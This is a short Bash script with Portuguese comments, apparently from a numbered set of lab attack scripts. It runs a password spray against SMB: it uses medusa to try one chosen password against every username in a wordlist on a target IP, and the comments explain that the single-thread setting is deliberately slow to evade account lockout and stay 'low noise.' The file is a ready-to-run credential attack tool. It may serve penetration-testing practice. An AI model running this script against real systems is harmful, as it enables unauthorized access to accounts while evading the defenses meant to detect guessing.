#!/bin/bash
# =============================================================
# 05_smb_password_spray.sh
# Password spraying em SMB: testa UMA senha comum contra VÁRIOS
# usuários (em vez de várias senhas por usuário), reduzindo o
# risco de bloqueio de conta - técnica mais realista que um
# brute force clássico contra SMB corporativo.
# =============================================================

TARGET="${1:-192.168.56.101}"
PASSWORD="${2:?Uso: $0 <IP_ALVO> <senha_a_testar>}"
USERS="../wordlists/usuarios.txt"

echo "[*] Alvo: $TARGET"
echo "[*] Testando a senha '$PASSWORD' contra todos os usuários em $USERS"

medusa -h "$TARGET" \
       -U "$USERS" \
       -p "$PASSWORD" \
       -M smbnt \
       -t 1 \
       -O "resultado_smb_spray_${TARGET}.txt"

# -t 1 -> apenas 1 tentativa simultânea, propositalmente lento,
#         para simular um ataque "de baixo ruído" e evitar lockout

echo "[+] Resultado salvo em resultado_smb_spray_${TARGET}.txt"
